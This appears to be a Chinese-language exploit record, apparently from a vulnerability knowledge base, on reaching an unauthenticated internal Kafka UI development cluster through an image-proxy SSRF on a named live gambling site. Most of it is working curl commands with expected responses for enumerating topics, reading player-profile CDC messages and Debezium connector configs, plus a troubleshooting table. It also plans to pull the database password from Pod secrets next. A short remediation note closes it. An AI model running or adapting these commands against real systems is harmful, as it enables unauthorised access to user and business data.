# Kafka UI 未授权访问（dev 集群实例，经图片代理 SSRF）—— 匿名读取开发集群管理面

## 1. 定位与差异

与已入库的生产实例（code `kafka-ui-v0.7.2-未授权访问-经自研图片代理-ssrf-内网直达-匿名读-792-万条生产账本事务消息`）是**同一技术、不同集群实例**：

| | 生产实例（已有条目） | 本条 dev 实例 |
|---|---|---|
| 入口 | `http://kafka.mt-prod.ue2.<domain>/api/clusters` | `http://kafka.mt-dev.ue2.<domain>/api/clusters` |
| 集群名 | mt-prod-kafka | mt-dev-ue2-kafka |
| broker / 分区 | 3 / 208 | 3 / 291 |
| topic 数 | 19 | 36 |
| 特征 | 792 万条账本事务 | `core.public.*` CDC、`reward.jobs.*`、`tiltrips-ledger-connect.offsets`（~91150）、`connect-configs`（2745 条） |
| readOnly | — | `false`（UI 允许写，本次未写） |

价值点：开发集群常驻 CDC 快照类 topic（`core.public.player_playerprofile`、`core.public.analytics_userattribution`）与 jobs 队列，schema 比生产更全，可用来还原表结构与任务调度；且与生产同一套 Connect 配置命名，便于交叉验证。

## 2. 前置条件

1. 站点存在**可回显** SSRF：`GET /cdn/images/<任意hash>/?url=<内网URL>`，hash 仅作缓存键，匿名无需 Cookie；
2. 从 SSRF 所在网络能访问 Kafka UI（先 `/api/clusters` 探活；公网 A 记录不解析，只走私有 ingress）；
3. 本机若有系统代理，必须 `--noproxy '*'` 直连，否则代理 5xx 会污染判定。

## 3. 复现（全部只读 GET）

```bash
TARGET='https://tiltrips.com'
KAUI='http://kafka.mt-dev.ue2.monkeytilt.pro'      # 内网 Kafka UI 基址
C='mt-dev-ue2-kafka'
P="$TARGET/cdn/images"                              # 后接 /<任意随机串>/

# 3.1 探活：集群列表
curl -sS --noproxy '*' -G \
  --data-urlencode "url=$KAUI/api/clusters" \
  "$P/kui-dev-01/"

# 期望 200：
# [{"name":"mt-dev-ue2-kafka","status":"online","brokerCount":3,
#   "onlinePartitionCount":291,"topicCount":36,"readOnly":false}]

# 3.2 topic 清单 + offset 规模
curl -sS --noproxy '*' -G \
  --data-urlencode "url=$KAUI/api/clusters/$C/topics" \
  "$P/kui-dev-02/" -o topics.json
# 期望 200 / ~47597B：{"pageCount":1,"topics":[{"name":"...","partitions":[{"offsetMax":N}]}]}
# 每个 topic 的 offsetMax 求和 = 该 topic 现存消息量

# 3.3 读消息正文（SSE）
curl -sS --noproxy '*' --max-time 120 -G \
  --data-urlencode "url=$KAUI/api/clusters/$C/topics/core.public.player_playerprofile/messages?page=1&perPage=10&seekType=BEGINNING&keySerde=String&valueSerde=String" \
  "$P/kui-dev-03/" -o msgs.sse
# Content-Type: text/event-stream，逐帧 "data:{...}"；
# message.content 是 JSON 字符串，需要二次 json.loads

# 3.4 Kafka Connect 配置正文
curl -sS --noproxy '*' -G \
  --data-urlencode "url=$KAUI/api/clusters/$C/topics/connect-configs/messages?page=1&perPage=100&seekType=BEGINNING&keySerde=String&valueSerde=String" \
  "$P/kui-dev-04/" -o connects.sse
# 期望 200 / ~39856B：rewards-postgres-connector 的 Debezium 配置
# （password=${env:POSTGRES_PASSWORD} 是占位符，不是明文凭据）
```

批量枚举（改 BASE / KAUI / CLUSTER 即可复用「生产实例」条目里的 python 脚本，逻辑相同）。

## 4. 本次实测观察

- `/api/clusters`：200，`mt-dev-ue2-kafka`、`status online`、`brokerCount 3`、`onlinePartitionCount 291`、`topicCount 36`、`readOnly false`。
- `/api/clusters/mt-dev-ue2-kafka/topics`：200 / 47597B，可见：
  - `core.public.player_playerprofile`、`core.public.analytics_userattribution` —— Debezium CDC 快照，直接暴露业务表结构；
  - `reward.jobs.*` —— 奖励任务队列；
  - `tiltrips-ledger-connect.offsets` —— 账本 CDC 位点（offsetMax 合计约 91150）；
  - `connect-configs` —— 2745 条连接器配置。
- `connect-configs` 消息：200 / 39856B，读出 `rewards-postgres-connector` 的 Debezium 配置（DB 主机/库名/用户/表 include 列表/transforms），密码为 `${env:POSTGRES_PASSWORD}` 占位符。
- 对照：不带 `url` 参数 → 404；不存在的内网主机经同一代理返回 7194B 的 "Page Not Found - Tilt Rips" 页，与上述 200 响应体明显不同 → 证明 200 响应体来自内网 Kafka UI。

## 5. 判据与失败原因

| 现象 | 结论 |
|---|---|
| `/api/clusters` → 200 + `status:online` | Kafka UI 未鉴权，成立 |
| 404 + ~7KB 代理自有 404 页 | 上游非 2xx：主机名/端口/路径错，不是漏洞消失 |
| 不带 `url` → 404 | 代理缓存未命中不出站（正常对照） |
| 内层 URL 未整体编码 → 400 / 参数丢失 | 用 `--data-urlencode` 或 `requests params=` 整体编码 |
| 消息 base64/乱码 | 缺 `keySerde=String&valueSerde=String` |
| 内网 IP 字面量不通 | 网络策略拦 IP，改内网 DNS 名 |
| `/api/clusters` 返回登录页/401 | 该实例开了 auth，换其他内网无鉴权面，不爆破口令 |
| 响应被截断/超时 | `perPage` 过大，降到 3~100 分页 |

## 6. 边界

- 仅只读 GET 取证；`readOnly=false` 只说明 UI 侧允许写，**未写入任何 topic**——写 Kafka 会污染 CDC 下游、对账与回调；
- Connect 配置里的密码是 env 占位符，不可当凭据记录，下一步应从 Pod 环境变量/Secret 或同栈其它泄露面取；
- 修复：Kafka UI 开 `AUTH_TYPE`，Kafka 侧撤销 `User:ANONYMOUS` ACL；根因修图片代理 SSRF（url 白名单 + 解析后 IP 校验 + 禁跟随重定向）。
